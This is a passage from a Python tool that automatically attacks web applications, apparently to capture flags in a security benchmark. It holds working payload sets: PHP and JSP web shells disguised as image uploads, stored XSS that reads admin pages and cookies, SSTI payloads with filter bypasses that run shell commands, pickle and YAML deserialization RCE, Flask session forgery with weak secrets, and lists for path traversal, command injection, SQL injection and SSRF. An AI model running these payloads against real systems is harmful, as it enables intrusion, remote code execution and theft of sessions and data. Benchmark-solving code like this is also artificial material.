                    ("shell.php5", shell, "image/jpeg"),
                    ("shell.php7", shell, "application/x-php"),
                    ("shell.phtml", shell, "image/jpeg"),
                    ("shell.php.jpg", shell, "image/jpeg"),
                    ("shell.jpg.php", shell, "image/jpeg"),
                    ("shell.jsp", '<% Runtime.getRuntime().exec('
                     'request.getParameter("c")); %>', "image/jpeg"),
                    ("x.svg", '<svg xmlns="http://www.w3.org/2000/svg">'
                     '<script>fetch("/flag").then(r=>r.text())'
                     '.then(t=>document.title=t)</script></svg>',
                     "image/svg+xml"),
                    ("x.html", "<script>fetch('/flag').then(r=>r.text())"
                     ".then(t=>document.body.innerHTML+=t)</script>",
                     "text/html")):
                boundary = "----xben" + secrets.token_hex(8)
                chunks = []
                for f in form["fields"]:
                    if f["type"] == "file":
                        chunks.append(
                            f"--{boundary}\r\nContent-Disposition: form-data; "
                            f"name=\"{f['name']}\"; filename=\"{fname}\"\r\n"
                            f"Content-Type: {ctype}\r\n\r\n{content}\r\n")
                    elif f["type"] not in ("submit", "button"):
                        chunks.append(
                            f"--{boundary}\r\nContent-Disposition: form-data; "
                            f"name=\"{f['name']}\"\r\n\r\n"
                            f"{self.fill(form).get(f['name'], 'test')}\r\n")
                chunks.append(f"--{boundary}--\r\n")
                status, final, text, _ = sess.request(
                    "POST", action, raw="".join(chunks).encode(),
                    content_type=f"multipart/form-data; boundary={boundary}")
                self.absorb(final, text)
                guesses = [f"/uploads/{fname}", f"/upload/{fname}",
                           f"/files/{fname}", f"/{fname}",
                           f"/static/uploads/{fname}", f"/media/{fname}"]
                guesses += [urllib.parse.urlsplit(u).path
                            for u in self.links if fname in u]
                for guess in dict.fromkeys(guesses):
                    self.get(sess, self.url(guess) + "?c=" +
                             urllib.parse.quote(CAT))

    def phase_xss(self):
        log("phase: xss (stored payloads, in-app exfil + bot-wait re-crawl)")
        # No external exfiltration: payloads POST whatever they can read
        # (flag/admin pages, cookies) back into a writable form of the
        # same app, where a later crawl (ours) can read it. This gives a
        # bot-mediated stored XSS an in-scope return channel.
        sinks = []
        for page, form in self.forms:
            if form["method"] != "post":
                continue
            if any(f["type"] == "password" for f in form["fields"]):
                continue
            action = urllib.parse.urljoin(page, form["action"] or page)
            text_fields = [f["name"] for f in form["fields"]
                           if f["type"] not in ("hidden", "submit",
                                                "button", "file")]
            if text_fields and self.same_origin(action):
                sinks.append((urllib.parse.urlsplit(action).path,
                              text_fields[0]))
        sinks = list(dict.fromkeys(sinks))[:3] or [("/comments", "content"),
                                                    ("/posts", "content")]
        payloads = []
        for sink_path, sink_field in sinks:
            js = (
                "Promise.all(['/flag','/admin','/api/flag','/dashboard']"
                ".map(u=>fetch(u).then(r=>r.text()).catch(()=>'')))"
                ".then(a=>fetch('" + sink_path + "',{method:'POST',"
                "headers:{'Content-Type':'application/x-www-form-urlencoded'},"
                "body:'" + sink_field + "='+encodeURIComponent("
                "document.cookie+' '+a.join(' '))}))")
            payloads += [
                f"<script>{js}</script>",
                f"<img src=x onerror=\"{js}\">",
                f"\"><svg onload=\"{js}\">",
                f"'><svg onload=\"{js}\">",
                f"<details open ontoggle=\"{js}\">x</details>",
                f"javascript:{js}",
            ]
        payloads += [
            "<script>fetch('/flag').then(r=>r.text()).then(t=>"
            "document.body.innerHTML+=t)</script>",
            "\"><svg onload=alert(1)>",
            "<script>alert(document.cookie)</script>",
        ]
        pts = [p for p in self.rank(
            self.points(),
            ("comment", "name", "title", "content", "bio", "search", "q",
             "message", "post", "feedback", "review", "description"))
            if p[3].lower() not in ("password", "pass")]
        submitted = 0
        for point in pts[:14]:
            for payload in payloads:
                self.send_point(self.best_sessions(1)[0], point, payload)
                submitted += 1
        # Report/contact forms that take a URL: hand the bot a same-app
        # URL carrying a reflected payload.
        for page, form in self.forms:
            url_fields = [f["name"] for f in form["fields"]
                          if "url" in f["name"].lower()
                          or "link" in f["name"].lower()]
            if not url_fields:
                continue
            for payload in payloads[:4]:
                target = self.base + "?q=" + urllib.parse.quote(payload)
                self.submit(self.best_sessions(1)[0], page, form,
                            {url_fields[0]: target})
        if submitted:
            # Bots often poll on an interval; wait and re-crawl.
            for delay in (3, 8, 20):
                if time.monotonic() + delay > self.deadline:
                    break
                time.sleep(delay)
                for sess in self.best_sessions(2):
                    self.crawl(sess, COMMON_PATHS, max_pages=45)

    def phase_headers_cookies_path(self):
        log("phase: header/cookie/path injection points")
        sess = self.best_sessions(1)[0]
        payloads = ["{{7*7}}",
                    "{{config.__class__.__init__.__globals__['os']"
                    ".popen('" + CAT + "').read()}}",
                    "; " + CAT, "$( " + CAT + " )",
                    "<svg onload=alert(1)>",
                    "../../flag", "/flag"]
        pages = ["/", "/admin"] + [urllib.parse.urlsplit(u).path
                                   for u in sorted(self.links)[:6]]
        for payload in payloads:
            for header in ("User-Agent", "Referer", "X-Forwarded-For"):
                for path in pages[:4]:
                    sess.request("GET", self.url(path),
                                 headers={header: payload})
            for cookie in ("lang", "theme", "user", "name", "template"):
                sess.request("GET", self.url("/"), headers={
                    "Cookie": f"{cookie}={urllib.parse.quote(payload)}"})
        # Path-segment probes: traversal + template/XSS in the path itself.
        for path in ("/static/../flag", "/static/..%2fflag",
                     "/files/%2e%2e%2fflag", "/download/../flag.txt",
                     "/%7B%7B7*7%7D%7D", "/%3Csvg%20onload=alert(1)%3E",
                     "/..;/flag", "/admin/..;/flag"):
            self.get(sess, self.url(path))


def _b64url(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def _deser_payloads():
    """Generic insecure-deserialization payloads (no per-challenge data).

    Each tries to make the deserializer itself read a flag file and return
    the contents, so a hit surfaces in whatever the app echoes/stores.
    """
    payloads = []
    # Python pickle (protocol 0, hand-written; never unpickled locally).
    for expr in ("open('/flag').read()", "open('/flag.txt').read()",
                 "__import__('os').popen('cat /flag* /app/flag*').read()"):
        raw = f"cbuiltins\neval\n(S{expr!r}\ntR.".encode()
        payloads.append(base64.b64encode(raw).decode())
        payloads.append(raw.decode())
    # PHP serialized objects / arrays with privilege flips.
    payloads += [
        'O:8:"stdClass":2:{s:4:"role";s:5:"admin";s:5:"admin";b:1;}',
        'a:3:{s:4:"role";s:5:"admin";s:8:"username";s:5:"admin";'
        's:5:"admin";b:1;}',
        'O:4:"User":3:{s:2:"id";i:1;s:4:"role";s:5:"admin";'
        's:8:"username";s:5:"admin";}',
    ]
    # Node node-serialize style function payload.
    payloads.append(json.dumps({
        "rce": "_$$ND_FUNC$$_function(){return require('child_process')"
               ".execSync('cat /flag /flag.txt').toString()}()",
        "role": "admin"}))
    # YAML unsafe-load payloads.
    payloads += [
        "!!python/object/apply:os.popen [\"cat /flag /flag.txt\"]",
        "!!python/object/apply:builtins.eval [\"open('/flag').read()\"]",
        "--- !ruby/object:Gem::Requirement\nrequirements: !ruby/object:"
        "Gem::Package::TarReader\n",
    ]
    # Java serialized stream header probe (gadget chains need app libs;
    # this at least exercises Java-deser endpoints with a benign object).
    payloads.append(base64.b64encode(
        bytes.fromhex("aced0005737200116a6176612e6c616e672e496e7465676572"
                      "12e2a0a4f7818702000149005c76616c7565787200106a617661"
                      "2e6c616e672e4e756d62657286ac951d0b94e08b0200007870"
                      "00000001")).decode())
    return payloads


def _role_flips(value):
    """Privilege flips for plain/JSON/base64/PHP-serialized cookie values."""
    variants = ["admin", "1", "true",
                json.dumps({"role": "admin", "isAdmin": True, "id": 1,
                            "username": "admin"}),
                base64.b64encode(json.dumps(
                    {"role": "admin", "isAdmin": True, "id": 1,
                     "username": "admin"}).encode()).decode()]
    if not value:
        return variants
    texts = [value]
    try:
        texts.append(base64.b64decode(
            value + "=" * (-len(value) % 4)).decode("utf-8", "replace"))
    except Exception:
        pass
    for text in texts:
        if not any(k in text for k in ("user", "role", "admin", "isAdmin",
                                       "false", "guest")):
            continue
        for old, new in (("user", "admin"), ("guest", "admin"),
                         ("false", "true"), ('"role":"user"',
                                              '"role":"admin"'),
                         ('s:4:"user"', 's:5:"admin"'),
                         ("isAdmin\":false", "isAdmin\":true")):
            if old in text:
                flipped = text.replace(old, new)
                variants += [flipped,
                             base64.b64encode(flipped.encode()).decode()]
    return variants


def _flask_forgeries(value, weak_secrets):
    """Re-sign a Flask/itsdangerous-style session with weak secrets after
    flipping privilege keys. itsdangerous URLSafeTimedSerializer uses
    HMAC-SHA1 with key derivation 'hmac' over salt 'cookie-session'."""
    variants = []
    payload_b64 = value.split(".")[0].lstrip(".")
    try:
        raw = base64.urlsafe_b64decode(
            payload_b64 + "=" * (-len(payload_b64) % 4))
        if raw[:1] == b"\x78":  # zlib-compressed payload
            import zlib
            raw = zlib.decompress(raw)
        data = json.loads(raw)
    except Exception:
        return variants
    if not isinstance(data, dict):
        return variants
    forged = dict(data, role="admin", isAdmin=True, admin=True,
                  is_admin=True, username="admin", user_id=1, id=1)
    body = _b64url(json.dumps(forged, separators=(",", ":"),
                              sort_keys=True).encode())
    for secret in weak_secrets:
        derived = hmac.new(secret.encode(), b"cookie-session",
                           hashlib.sha1).digest()
        sig = _b64url(hmac.new(derived, body.encode(),
                               hashlib.sha1).digest())
        variants.append(f"{body}.{sig}")
    return variants


def _payload_sets():
    lfi_targets = ["flag", "flag.txt", "flag.php", "/flag", "/flag.txt",
                   "/app/flag", "/app/flag.txt", "/var/www/html/flag.txt",
                   "config.php", "../config.php", "/etc/passwd",
                   "/proc/self/environ", "../../proc/self/environ"]
    lfi = []
    for prefix in ("", "../", "../../", "../../../", "../../../../",
                   "../../../../../", "....//....//", "....//....//....//",
                   "%2e%2e%2f%2e%2e%2f", "..%2f..%2f", "..%252f..%252f",
                   "..;/..;/", "....\\/....\\/"):
        for target in ("flag", "flag.txt"):
            lfi.append(prefix + target)
    lfi += lfi_targets
    lfi += [t + "%00" for t in ("../flag", "../../flag.txt")]
    lfi += [t + ";.txt" for t in ("../flag", "flag")]
    lfi += [f"php://filter/convert.base64-encode/resource={r}"
            for r in ("flag", "flag.txt", "../flag", "config", "config.php",
                      "index", "index.php", "/flag")]
    lfi += ["php://filter/read=string.rot13/resource=flag",
            "data://text/plain;base64," + base64.b64encode(
                b"<?php system($_GET['c']); ?>").decode(),
            "expect://id", "/var/log/apache2/access.log",
            "/var/log/nginx/access.log", "../../var/log/apache2/access.log"]
    cmd = []
    for sep in ("; ", ";", "| ", "|", "&& ", "&&", "|| ", "\n", "& ",
                "`", "$(", "' ; ", '"; ', ") ; ", "} ; "):
        cmd.append(sep + CAT + ("`" if sep == "`" else
                                ")" if sep == "$(" else ""))
    cmd += [f"127.0.0.1;{CAT}", f"127.0.0.1 && {CAT}", f"127.0.0.1|{CAT}",
            f"test; {CAT}", f";id;{CAT}",
            "127.0.0.1;cat${IFS}/flag", ";cat${IFS}/flag.txt",
            ";cat</flag", "|cat</flag.txt", "$(cat</flag)",
            "`cat /flag`", "a;cat /flag;#", "127.0.0.1%0a" + CAT,
            "--help; " + CAT, "-oProxyCommand=" + CAT]
    ssti = [
        "{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}", "{{config}}",
        "{{config.items()}}", "{{self}}", "{% print(7*7) %}",
        "{{''.__class__.__mro__[1].__subclasses__()}}",
        "{{config.__class__.__init__.__globals__['os'].popen('"
        + CAT + "').read()}}",
        "{{''.__class__.__mro__[1].__subclasses__()[396]('" + CAT +
        "',shell=True,stdout=-1).communicate()}}",
        "{% for x in ().__class__.__base__.__subclasses__() %}"
        "{% if 'warning' in x.__name__ %}{{x()._module.__builtins__"
        "['__import__']('os').popen('" + CAT + "').read()}}"
        "{% endif %}{% endfor %}",
        # Filter/encoding bypass shapes (attr, concat, request object).
        "{{request|attr('application')|attr('\\x5f\\x5fglobals\\x5f\\x5f')"
        "|attr('\\x5f\\x5fgetitem\\x5f\\x5f')('\\x5f\\x5fbuiltins\\x5f\\x5f')"
        "|attr('\\x5f\\x5fgetitem\\x5f\\x5f')('\\x5f\\x5fimport\\x5f\\x5f')"
        "('os')|attr('popen')('" + CAT + "')|attr('read')()}}",
        "{{config|attr('__class__')|attr('__init__')|attr('__globals__')"
        "['os']|attr('popen')('" + CAT + "')|attr('read')()}}",
        "{{''|attr('__cla'+'ss__')|attr('__mr'+'o__')}}",
        "{{cycler.__init__.__globals__.os.popen('" + CAT + "').read()}}",
        "{{joiner.__init__.__globals__.os.popen('" + CAT + "').read()}}",
        "{{namespace.__init__.__globals__.os.popen('" + CAT + "').read()}}",
        "{{lipsum.__globals__.os.popen('" + CAT + "').read()}}",
        "${__import__('os').popen('" + CAT + "').read()}",
        "<%= system('" + CAT + "') %>",
        "{{_self.env.registerUndefinedFilterCallback('exec')}}"
        "{{_self.env.getFilter('" + CAT + "')}}",
        "{php}system('" + CAT + "');{/php}",
        "${\"freemarker.template.utility.Execute\"?new()('" + CAT + "')}",
        "#set($e=\"exp\")$e.getClass().forName(\"java.lang.Runtime\")"
        ".getMethod(\"exec\",$e.getClass().forName(\"java.lang.String\"))"
        ".invoke($e.getClass().forName(\"java.lang.Runtime\")"
        ".getMethod(\"getRuntime\",null).invoke(null,null),\"" + CAT + "\")",
        # Blind variants: copy the flag somewhere web-readable, then the
        # crawl between phases picks it up.
        "{{config.__class__.__init__.__globals__['os'].popen("
        "'cp /flag static/flag.txt; cp /flag ./flag.txt; "
        "cp /flag /tmp/flag.txt').read()}}",
    ]
    sqli = ["' OR '1'='1", "' OR 1=1-- ", "admin'-- ", "' OR 1=1#",
            "1 OR 1=1", "' OR 'x'='x", "1' AND '1'='1",
            "1 UNION SELECT flag-- ", "1 UNION SELECT flag,2-- ",
            "1 UNION SELECT flag,2,3-- ", "1 UNION SELECT flag,2,3,4-- ",
            "1 UNION SELECT flag,2,3,4,5-- ",
            "' UNION SELECT flag FROM flags-- ",
            "' UNION SELECT flag,2,3-- ",
            "' UNION SELECT group_concat(flag) FROM flags-- ",
            "' UNION SELECT group_concat(table_name),2 FROM "
            "information_schema.tables-- ",
            "1; SELECT flag FROM flags-- ",
            "1' UNION SELECT NULL,flag FROM flags-- "]
    ssrf = ["http://127.0.0.1/flag", "http://127.0.0.1/admin",
            "http://localhost/flag", "http://localhost/admin",
            "http://0.0.0.0/flag", "file:///flag", "file:///flag.txt",
            "file:///app/flag.txt", "http://127.0.0.1:80/flag",
            "http://0x7f000001/flag", "http://[::1]/flag",
            "http://2130706433/flag"]
    for port in (5000, 8000, 8080, 3000, 9000, 8888):
        ssrf += [f"http://127.0.0.1:{port}/flag",
                 f"http://127.0.0.1:{port}/admin"]
    return lfi, cmd, ssti, sqli, ssrf


def _run(client, description=""):
    anon = client.session("anon")
    log("phase: crawl + common paths")
    client.crawl(anon, COMMON_PATHS, max_pages=90)
    # Header-based admin bypass attempts.
    for headers in ({"X-Forwarded-For": "127.0.0.1"},
                    {"X-Real-IP": "127.0.0.1"},
                    {"X-Original-URL": "/admin"},
                    {"X-Rewrite-URL": "/admin"},
                    {"X-Custom-IP-Authorization": "127.0.0.1"}):
        for path in ("/admin", "/flag", "/"):
            anon.request("GET", client.url(path), headers=headers)
    client.phase_auth()
    client.phase_api()
    client.crawl(client.best_sessions(1)[0], sorted(client.links)[:40],
                 max_pages=40)

    desc = (description or "").lower()
    lfi, cmd, ssti, sqli, ssrf = _payload_sets()
    phases = [
        ("idor", client.phase_idor),
        ("lfi/path-traversal", lambda: client.probe_points(
            "lfi/path-traversal",
            ("file", "path", "page", "template", "include", "doc",
             "name", "load", "view", "lang", "language", "download"), lfi)),
        ("command-injection", lambda: client.probe_points(
            "command-injection",
            ("cmd", "command", "host", "ip", "ping", "exec", "shell",
             "query", "input", "name", "search", "domain", "url"), cmd)),
        ("ssti", lambda: client.probe_points(
            "ssti", ("name", "search", "q", "query", "comment", "title",
                     "content", "template", "greeting", "input", "author"),
            ssti)),
        ("sqli", lambda: client.probe_points(
            "sqli", ("id", "search", "q", "query", "user", "name",
                     "category", "product"), sqli)),
        ("ssrf", lambda: client.probe_points(
            "ssrf", ("url", "uri", "redirect", "fetch", "link", "src",
                     "image", "callback", "next"), ssrf)),
        ("graphql/nosqli", client.phase_graphql),
        ("jwt/deser", client.phase_jwt_and_deser),
        ("xxe", client.phase_xxe),
        ("upload", client.phase_upload),
        ("headers/cookies/path", client.phase_headers_cookies_path),
        ("xss", client.phase_xss),
    ]
    # Description hints only reorder generic phases (tier-A text).
    hint_order = [("template", "ssti"), ("ssti", "ssti"),
                  ("command injection", "command-injection"),
                  ("inject", "command-injection"),
                  ("deserial", "jwt/deser"), ("graphql", "graphql/nosqli"),
                  ("nosql", "graphql/nosqli"), ("mongo", "graphql/nosqli"),
                  ("cross-site", "xss"), ("xss", "xss"),
                  ("file inclusion", "lfi/path-traversal"),
                  ("path traversal", "lfi/path-traversal"),
                  ("sql", "sqli"), ("idor", "idor"), ("object", "idor"),
                  ("credential", "idor"), ("upload", "upload"),
                  ("xxe", "xxe"), ("xml", "xxe")]
    for keyword, phase_name in hint_order:
        if keyword in desc:
            phases.sort(key=lambda p: 0 if p[0] == phase_name else 1)
            break
    for _name, fn in phases:
        fn()
        # New pages/forms may have appeared; one more crawl pass.
        client.crawl(client.best_sessions(1)[0],
                     sorted(client.links)[:30], max_pages=30)
    log(f"unsolved after {client.requests} requests")


def main():
    for var in ("FLAG", "flag"):
        os.environ.pop(var, None)  # never learn the answer from the env
    base = os.environ.get("BENCH_URL", "").strip()
    if not base:
        log("BENCH_URL not set")
        return 2
    try:
        budget = min(float(os.environ.get("EXECUTOR_BUDGET_SECONDS", "1500")),
                     1740.0)
        max_requests = int(os.environ.get("EXECUTOR_MAX_REQUESTS", "9000"))
        client = Client(base, budget, max_requests)
    except (ValueError, TypeError) as exc:
        log(f"refused: {exc}")
        return 2
    try:
        _run(client, os.environ.get("BENCH_DESCRIPTION", ""))
    except Found as found:
        print(found.flag)  # stdout is captured by the parent, never logged
        return 0
    except Budget:
        log("budget exhausted; unsolved")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
